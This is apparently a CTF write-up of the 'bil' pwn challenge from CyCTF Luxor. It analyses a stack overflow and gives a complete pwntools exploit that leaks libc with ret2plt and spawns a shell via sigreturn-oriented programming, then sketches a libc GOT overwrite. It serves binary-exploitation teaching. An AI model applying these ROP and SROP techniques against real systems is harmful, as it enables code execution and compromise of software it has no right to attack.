---
title: "bil pwn challenge from CyCTF Luxor: ret2plt and SROP"
description: "A classic stack overflow: leak libc with ret2plt, then use sigreturn-oriented programming to call execve and get a shell."
tags: [pwn, binary-exploitation, exploit-development, ctf]
cover: /assets/img/cyctf-luxor/cover.png
medium: https://k45w4ra.medium.com/bil-pwn-challenge-from-cyctf-luxor-9006aa87b5a9
---
<details class="toc" markdown="1">
<summary>Contents</summary>

* toc
{:toc}

</details>

## Analysis

First I ran `checksec` to see the mitigations on the binary:

```text
checksec ./app_patched
    Arch:       amd64-64-little
    RELRO:      Full RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x3fa000)
    RUNPATH:    b'.'
    SHSTK:      Enabled
    IBT:        Enabled
    Stripped:   No
```

- **Full RELRO:** we can't overwrite the GOT.
- **No stack canary:** we can overflow the stack without leaking the canary or overwriting the master canary.
- **NX enabled:** we need a ROP chain.
- **No PIE (0x3fa000):** the binary has the same addresses on every run, so we don't need to leak its base.

### The disassembly

```bash
objdump -d ./app -M intel
```

The binary uses `puts`, `read` and `setvbuf`. I know that from the `.plt` section:

```objdump
0000000000401060 <puts@plt>:
  401060:       f3 0f 1e fa             endbr64
  401064:       f2 ff 25 6d 2f 00 00    bnd jmp QWORD PTR [rip+0x2f6d]        # 403fd8 <puts@GLIBC_2.2.5>
  40106b:       0f 1f 44 00 00          nop    DWORD PTR [rax+rax*1+0x0]
```

```objdump
0000000000401070 <read@plt>:
  401070:       f3 0f 1e fa             endbr64
  401074:       f2 ff 25 65 2f 00 00    bnd jmp QWORD PTR [rip+0x2f65]        # 403fe0 <read@GLIBC_2.2.5>
  40107b:       0f 1f 44 00 00          nop    DWORD PTR [rax+rax*1+0x0]
```

```objdump
0000000000401080 <setvbuf@plt>:
  401080:       f3 0f 1e fa             endbr64
  401084:       f2 ff 25 5d 2f 00 00    bnd jmp QWORD PTR [rip+0x2f5d]        # 403fe8 <setvbuf@GLIBC_2.2.5>
  40108b:       0f 1f 44 00 00          nop    DWORD PTR [rax+rax*1+0x0]
```

To make the exploit easier, the author (@flex) also added a function called `pop_rdi_ret` that contains a `pop rdi; ret` gadget:

```objdump
0000000000401176 <pop_rdi_ret>:
  401176:       f3 0f 1e fa             endbr64
  40117a:       5f                      pop    rdi
  40117b:       c3                      ret
  40117c:       90                      nop
  40117d:       0f 0b                   ud2
```

### The main function

```objdump
0000000000401211 <main>:
  401211:       f3 0f 1e fa             endbr64
  401215:       55                      push   rbp
  401216:       48 89 e5                mov    rbp,rsp
  401219:       e8 61 ff ff ff          call   40117f <setup>
  40121e:       e8 a3 ff ff ff          call   4011c6 <vuln>
  401223:       48 8d 05 e8 0d 00 00    lea    rax,[rip+0xde8]        # 402012 <_IO_stdin_used+0x12>
  40122a:       48 89 c7                mov    rdi,rax
  40122d:       e8 2e fe ff ff          call   401060 <puts@plt>
  401232:       b8 00 00 00 00          mov    eax,0x0
  401237:       5d                      pop    rbp
  401238:       c3                      ret
```

`main` calls `setup` and then `vuln`, so our bug will be in `vuln`.

### The vuln function

```objdump
00000000004011c6 <vuln>:
  4011c6:       f3 0f 1e fa             endbr64
  4011ca:       55                      push   rbp
  4011cb:       48 89 e5                mov    rbp,rsp
  4011ce:       48 83 ec 40             sub    rsp,0x40
  4011d2:       48 8d 05 2b 0e 00 00    lea    rax,[rip+0xe2b]        # 402004 <_IO_stdin_used+0x4>
  4011d9:       48 89 c7                mov    rdi,rax
  4011dc:       e8 7f fe ff ff          call   401060 <puts@plt>
  4011e1:       48 8d 45 c0             lea    rax,[rbp-0x40]
  4011e5:       ba 90 01 00 00          mov    edx,0x190
  4011ea:       48 89 c6                mov    rsi,rax
  4011ed:       bf 00 00 00 00          mov    edi,0x0
  4011f2:       e8 79 fe ff ff          call   401070 <read@plt>
  4011f7:       0f b6 45 c0             movzx  eax,BYTE PTR [rbp-0x40]
  4011fb:       3c 5a                   cmp    al,0x5a
  4011fd:       75 0f                   jne    40120e <vuln+0x48>
  4011ff:       48 8d 05 05 0e 00 00    lea    rax,[rip+0xe05]        # 40200b <_IO_stdin_used+0xb>
  401206:       48 89 c7                mov    rdi,rax
  401209:       e8 52 fe ff ff          call   401060 <puts@plt>
  40120e:       90                      nop
  40120f:       c9                      leave
  401210:       c3                      ret
```

`vuln` reads 0x190 bytes into a buffer of only 0x40 bytes. We know the buffer size from:

```nasm
lea    rax,[rbp-0x40]
```

And the size passed to `read` from:

```nasm
mov    edx,0x190
```

So this is a classic stack overflow. The buffer is 64 bytes, and with the 8 bytes of saved `rbp` after it, we start overwriting the return address after 72 bytes.

## The plan

1. **Leak libc.** We leak a libc address and calculate the libc base from it, using a ret2plt attack.
2. **Get a shell.** We use SROP: call the `sigreturn` syscall with a frame that sets up `execve`, with `rdi` pointing to `/bin/sh` and `rsi` and `rdx` set to zero:

```c
execve("/bin/sh", 0, 0)
```

## Leaking libc

ret2plt is a very basic attack. The binary has a GOT, a table of pointers to the functions it uses from libc. `puts` is one of them, so our chain looks like this:

```text
pop rdi; ret
got address of puts
plt address of puts
main function address
```

The PLT address of `puts` is the `puts@plt` stub we saw above. It jumps to the real `puts` in libc, which takes its argument from the registers:

```objdump
0000000000401060 <puts@plt>:
  401060:       f3 0f 1e fa             endbr64
  401064:       f2 ff 25 6d 2f 00 00    bnd jmp QWORD PTR [rip+0x2f6d]        # 403fd8 <puts@GLIBC_2.2.5>
  40106b:       0f 1f 44 00 00          nop    DWORD PTR [rax+rax*1+0x0]
```

So `pop rdi` takes the first value on the stack, the GOT address of `puts`, and puts it in `rdi`. Then `ret` takes the next value, `puts@plt`, and jumps to it. That prints the address of `puts` in libc.

But why does it print the libc address, and not the GOT address? Because the GOT entry is a pointer to the libc function:

```text
0xaddress2 : 0xaddress2 #puts@GLIBC_2.2.5
```

`puts(puts@got)` treats the GOT entry as a string and prints the bytes stored there, and those bytes are the libc address.

Finally, the chain returns to `main`, so we can overflow the buffer again and send the payload that gives us a shell.

## Getting a shell

After leaking `puts` and calculating the libc base, I took a `pop rax; ret` gadget, the `/bin/sh` address and a `syscall` gadget from libc, and built this chain:

```text
pop rax; ret;
15;
syscall
```

Syscall 15 is `sigreturn`. It reads a frame from the stack and sets all the registers from it, so we choose the values: `rax` is 59 (`execve`), `rdi` is the address of `/bin/sh`, and `rsi` and `rdx` are 0.

```python
frame = SigreturnFrame()
frame.rax = 59
frame.rdi = next(libc.search("/bin/sh\x00"))
frame.rsi = 0
frame.rdx = 0
frame.rip = rop.syscall[0]
```

## Final exploit

```python
#!/usr/bin/env python3
from pwn import *
exe = ELF("./app_patched")
libc = ELF("./libc.so.6")
ld = ELF("./ld-linux-x86-64.so.2")

context.binary = exe

def conn():
    if args.LOCAL:
        r = process([exe.path])
        if args.DEBUG:
            gdb.attach(r)
    else:
        r = remote("0.cloud.chals.io", 18850)
    return r

POP_RDI_RET = 0x000000000040117a # pop rdi ; ret
RET = 0x000000000040101a

def main():
    r = conn()

    payload = flat(
        b"A" * 72,
        POP_RDI_RET,
        exe.got["puts"],
        exe.plt["puts"],
        exe.sym["main"]
    )

    r.send(payload)
    r.recvline()

    leak = u64(r.recvline().strip().ljust(8, b"\x00"))
    libc.address = leak - libc.sym["puts"]


    rop = ROP(libc)

    frame = SigreturnFrame()
    frame.rax = 59
    frame.rdi = next(libc.search("/bin/sh\x00"))
    frame.rsi = 0
    frame.rdx = 0
    frame.rip = rop.syscall[0]


    payload = flat(
        b"A" * 72,
        rop.rax[0],
        15,
        rop.syscall[0],
        frame
    )

    pause()

    r.send(payload)

    # good luck pwning :)
    r.interactive()
if __name__ == "__main__":
    main()
```

## Alternative exploitation path

Another option would be to target **libc's writable GOT instead of the binary's GOT**, but this needs a **write primitive**.

The main binary is compiled with **Full RELRO**, which makes its GOT read-only. Shared libraries such as **libc** may still contain writable relocation entries, depending on how they were built. In our case, the memory mappings show that the part of libc containing its **GOT entries is mapped as writable**.

If we had an **arbitrary write**, we could overwrite a libc GOT entry with the address of a **one_gadget**.

The binary doesn't give us a write primitive directly, but we could build one with a **ROP chain** that calls `read`. Since `read` writes data we control to an address we choose, we could use it to overwrite a GOT entry inside libc.

Conceptually, the chain would look like this:

```text
pop rdi ; ret      -> 0
pop rsi ; ret      -> target_libc_got_entry
pop rdx ; ret      -> 8
read@plt
```

Which performs:

```c
read(0, target_libc_got_entry, 8);
```

This writes any 8-byte value we want to that address.

If we overwrite a suitable libc GOT entry (for example one that is reached during execution, such as `strlen`) with the address of a **one_gadget**, execution is redirected when another libc function, such as `puts`, calls it internally.

In this challenge, though, the intended and most reliable approach was to leak a libc address with **ret2plt** and then use **sigreturn-oriented programming (SROP)** to run `execve("/bin/sh", 0, 0)`, which directly spawns a shell.
